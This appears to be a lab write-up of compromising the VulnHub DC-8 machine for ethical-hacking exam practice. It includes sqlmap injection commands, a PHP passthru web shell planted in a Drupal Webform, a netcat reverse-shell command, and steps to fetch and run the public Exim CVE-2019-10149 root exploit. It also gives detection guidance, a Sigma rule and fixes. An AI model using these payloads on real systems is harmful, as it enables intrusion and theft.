---
title: "DC-8: Drupal SQLi to Cracked Hash to Root via a Local Exim Privilege Escalation"
type: lab
section: "Extra practice: EH practical exam prep"
source: VulnHub
attack: [T1595.001, T1595.003, T1190, T1110.002, T1078, T1505.003, T1059.004, T1105, T1068]
tools: [netdiscover, Nmap, sqlmap, hashID, John the Ripper, Gobuster, SearchSploit, netcat]
tags: [vulnhub, boot2root, drupal, sql-injection, password-cracking, exim, privilege-escalation]
---

# DC-8: Drupal SQLi to Cracked Hash to Root via a Local Exim Privilege Escalation

## Objective

Fully compromise DC-8 (VulnHub) from my own Kali machine on a VirtualBox host-only network. The box has one flag and needs root.

## Environment

- Attacker: Kali Linux, 192.168.56.102 (VirtualBox host-only network)
- Target: DC-8 (VulnHub), 192.168.56.120, mapped to `dc8` in `/etc/hosts`

## What I did

1. Found the target with a netdiscover ARP scan, added `192.168.56.120 dc8` to `/etc/hosts` and ran a service scan (`-A` covers Nmap's 1,000 most common ports):
   ```
   nmap -A dc8
   ```
   Two ports: 22 (OpenSSH 7.4p1) and 80 (Apache, Drupal 7).

2. The home page links to its content with a `nid` parameter. `?nid=1` worked normally, but a single quote (`?nid='`) returned a database error. The error message showed the query being built from the parameter in `mypages.module`, a custom module, so the flaw wasn't in Drupal itself.

3. Automated the injection with sqlmap:
   ```
   sqlmap -u "http://dc8/?nid=" --dbs --batch
   ```
   It confirmed four injection types (boolean-based blind, error-based, time-based blind and UNION query) on a MySQL (MariaDB) back end with two databases: `d7db` and `information_schema`.

4. Listed the tables in `d7db`, then dumped `users`:
   ```
   sqlmap -u "http://dc8/?nid=" --dbs -D d7db --tables --batch
   sqlmap -u "http://dc8/?nid=" --dbs -D d7db -T users --dump --batch
   ```
   This gave two accounts, `admin` and `john`, with Drupal 7 (`$S$`) password hashes. In `--batch` mode sqlmap also ran its own dictionary attack and printed `john`'s password, `turtle`, next to his hash.

5. Confirmed the format with hashID and cracked the hash again with John the Ripper:
   ```
   hashid hash.txt
   john hash.txt -w /usr/share/wordlists/rockyou.txt --format=drupal7
   john --show hash.txt
   ```
   John found the same password in under a second.

6. Enumerated paths with Gobuster, showing only `200` responses:
   ```
   gobuster dir --url http://dc8 -w /usr/share/seclists/Discovery/Web-Content/combined_directories.txt -s 200 -b ""
   ```
   It found the `/user` login page and other standard Drupal paths, so I logged in there as `john`.

7. `john` could edit the **Contact Us** page, which is built with the Webform module. Its **Webform > Form settings** tab has a "Confirmation message" field with a choice of text format, and that list included **PHP code** (Drupal 7's PHP filter).

8. Set the text format to **PHP code** and added a payload to the message:
   ```
   <?php passthru($_GET['cmd']); ?>
   ```

9. The code runs when the confirmation page is shown. `/node/3/done?sid=1&cmd=id` returned `uid=33(www-data)`, which confirmed RCE.

10. Passed `nc 192.168.56.102 4321 -e /bin/bash` as `cmd` and caught a shell as `www-data` with `rlwrap nc -lvnp 4321`.

11. Listed SUID files with `find / -perm -u=s -type f 2>/dev/null`. The list included `/usr/sbin/exim4`, the mail server. SearchSploit had a local root exploit for Exim 4.87 to 4.91 (CVE-2019-10149, "The Return of the WIZard").

12. Fetched the public exploit and ran it from `/tmp`:
    ```
    searchsploit -m 46996.sh
    python -m http.server 8096                     # on Kali
    wget http://192.168.56.102:8096/46996.sh       # on dc8, in /tmp
    chmod +x 46996.sh
    ./46996.sh -m netcat
    ```
    Exim 4.87 to 4.91 can be made to run a command hidden in a recipient address when it delivers a message, and it does this as root. The banner showed Exim 4.89. With `-m netcat`, the exploit starts a root shell listening on the target's own port 31337 and connects to it locally.

13. `id` returned `uid=0(root) gid=113(Debian-exim)`: full root, with Exim's group.

14. Read `/root/flag.txt`, the box's own congratulations message.

## What I found

- A custom Drupal module put the `nid` parameter straight into an SQL query, so anyone could read the database without logging in.
- `john`'s password was in a default wordlist. A strong hash format doesn't protect a weak password.
- `john` was an ordinary user but could edit a Webform page and choose the PHP code text format. That gave him authenticated RCE through a form's confirmation message, a less obvious version of the PHP filter problem on DC-7.
- Exim 4.89 was vulnerable to CVE-2019-10149, which gave root from any local shell without a `sudo` rule.

## How I found it

**Recon and SQL injection**

![ARP scan of the host-only network](images/dc8/01.png)
![/etc/hosts entry for dc8](images/dc8/02.png)
![nmap -A against dc8 — SSH and Apache/Drupal 7](images/dc8/03.png)
![DC-8 homepage — "very important message" banner](images/dc8/04.png)
![?nid=1 rendering cleanly as a baseline](images/dc8/05.png)
![?nid=' returning a raw MySQL syntax error — SQLi confirmed](images/dc8/06.png)
![sqlmap confirming the injection and enumerating databases](images/dc8/07.png)
![sqlmap --dbs output — d7db and information_schema](images/dc8/08.png)
![sqlmap enumerating the d7db schema's tables](images/dc8/09.png)
![sqlmap dumping the users table — admin and john, Drupal7-format hashes](images/dc8/10.png)

**Credential cracking and authenticated RCE**

![user row data, including the Drupal7 password hash for john](images/dc8/11.png)
![hashid confirming the Drupal > v7.x hash format](images/dc8/12.png)
![john cracking the hash against rockyou.txt in seconds](images/dc8/13.png)
![gobuster directory enumeration — no additional hidden paths](images/dc8/14.png)
![logged into Drupal as john](images/dc8/15.png)
![Contact Us webform node, viewable/editable by john](images/dc8/16.png)
![Webform form-components tab — Name/Email/Details fields](images/dc8/17.png)
![Form settings — confirmation message field, Filtered HTML by default](images/dc8/18.png)
![confirmation message saved after switching to the PHP code text format](images/dc8/19.png)
![form settings updated, PHP payload now stored as the confirmation message](images/dc8/20.png)

**RCE to reverse shell, privilege escalation, root**

![RCE confirmed — id executed via the rendered confirmation message](images/dc8/21.png)
![browser address bar showing the reverse-shell cmd payload about to be requested](images/dc8/22.png)
![shell caught as www-data, enumerating SUID binaries](images/dc8/23.png)
![sudo -i and searchsploit exim — CVE-2019-10149 candidates listed](images/dc8/24.png)
![searchsploit -m fetching the Exim 4.87-4.91 local privesc PoC](images/dc8/25.png)
![Python HTTP server on Kali, serving the exploit](images/dc8/26.png)
![wget pulling and chmod +x'ing the exploit on dc8](images/dc8/27.png)
![running the exploit with the netcat delivery mode — root-equivalent shell obtained](images/dc8/28.png)
![root shell confirmed, flag file read](images/dc8/29.png)

## Mistakes and corrections

- **John didn't use the wordlist I meant.** I wrote `-w /usr/share/wordlists/rockyou.txt`. John needs an equals sign (`--wordlist=/usr/share/wordlists/rockyou.txt`); without it, John used its default list, `password.lst`, and tried to read `rockyou.txt` as a file of hashes. The password was common enough to be in the default list, so it still worked.
- **Download location.** My first `wget` failed with "Permission denied" because `www-data` can't write to `/var/www/html`. `/tmp` worked.

## MITRE ATT&CK mapping

| Tactic | Technique | How it applies here |
|---|---|---|
| Reconnaissance | [T1595.001 Active Scanning: Scanning IP Blocks](https://attack.mitre.org/techniques/T1595/001/) | netdiscover host sweep and Nmap service scan |
| Reconnaissance | [T1595.003 Active Scanning: Wordlist Scanning](https://attack.mitre.org/techniques/T1595/003/) | Gobuster directory enumeration with a wordlist |
| Initial Access | [T1190 Exploit Public-Facing Application](https://attack.mitre.org/techniques/T1190/) | SQL injection in the `nid` parameter |
| Credential Access | [T1110.002 Brute Force: Password Cracking](https://attack.mitre.org/techniques/T1110/002/) | Drupal 7 hash cracked with John the Ripper |
| Initial Access | [T1078 Valid Accounts](https://attack.mitre.org/techniques/T1078/) | Drupal login as `john` |
| Persistence | [T1505.003 Server Software Component: Web Shell](https://attack.mitre.org/techniques/T1505/003/) | `passthru()` web shell in a Webform confirmation message |
| Execution | [T1059.004 Command and Scripting Interpreter: Unix Shell](https://attack.mitre.org/techniques/T1059/004/) | Reverse shell as `www-data` |
| Command and Control | [T1105 Ingress Tool Transfer](https://attack.mitre.org/techniques/T1105/) | Exploit script downloaded from Kali with `wget` |
| Privilege Escalation | [T1068 Exploitation for Privilege Escalation](https://attack.mitre.org/techniques/T1068/) | Exim local root flaw (CVE-2019-10149) |

## Detection

- **SQL injection on `nid`:** this parameter should only ever hold a number. A quote or an SQL keyword in it is a clear signal, and allowing only `^[0-9]+$` would have stopped the chain at the first step. sqlmap also caused 118 HTTP 500 errors in its first run.
- **Hash cracking:** the target can't log this. The controls are strong passwords and fixing the injection.
- **Web shell in Webform:** a request to `/node/3/done` with a `cmd` parameter appears in the access log. On the Drupal side, review which roles may use the PHP code text format. Ordinary editors never should.
- **Reverse shell:** the web server process starting a shell or `nc`.
- **Exim (CVE-2019-10149):** a mail recipient address that contains `${run{`, and the `exim4` process starting a shell or `nc`.

Example Sigma rule for the Exim escalation. The syntax has been checked with `sigma check`, but I haven't tested it against real logs.

```yaml
title: Shell or Netcat Spawned by Exim
id: d05eef6b-991a-43d8-a9aa-2f0ffbe85b87
status: experimental
description: Detects the Exim mail server starting a shell or netcat, consistent with CVE-2019-10149.
references:
    - https://www.openwall.com/lists/oss-security/2019/06/06/1
tags:
    - attack.privilege-escalation
    - attack.t1068
    - cve.2019-10149
logsource:
    category: process_creation
    product: linux
detection:
    selection:
        ParentImage|endswith:
            - '/exim'
            - '/exim4'
        Image|endswith:
            - '/sh'
            - '/bash'
            - '/dash'
            - '/nc'
            - '/ncat'
            - '/nc.traditional'
            - '/nc.openbsd'
    condition: selection
falsepositives:
    - Mail aliases or .forward files that pipe messages to a shell script
level: high
```

## Fix/remediation

- Use Drupal's database API with placeholders in the custom module, and check that `nid` is a number.
- Disable the PHP filter module, and take the PHP code text format away from every role that doesn't need it.
- Enforce stronger passwords and check them against a breached-password list.
- Update Exim to 4.92 or later, or to a distribution package with the fix.
- Turn off detailed database errors on production sites.

## Tools used

netdiscover, Nmap, sqlmap, hashID, John the Ripper, Gobuster, SearchSploit, netcat, rlwrap, Python's built-in HTTP server and the public Exim exploit (`raptor_exim_wiz`, EDB-46996).

---

[← DC-7](lab-dc7.md) · [All EH practical exam prep labs](README.md) · [DC-9 →](lab-dc9.md)
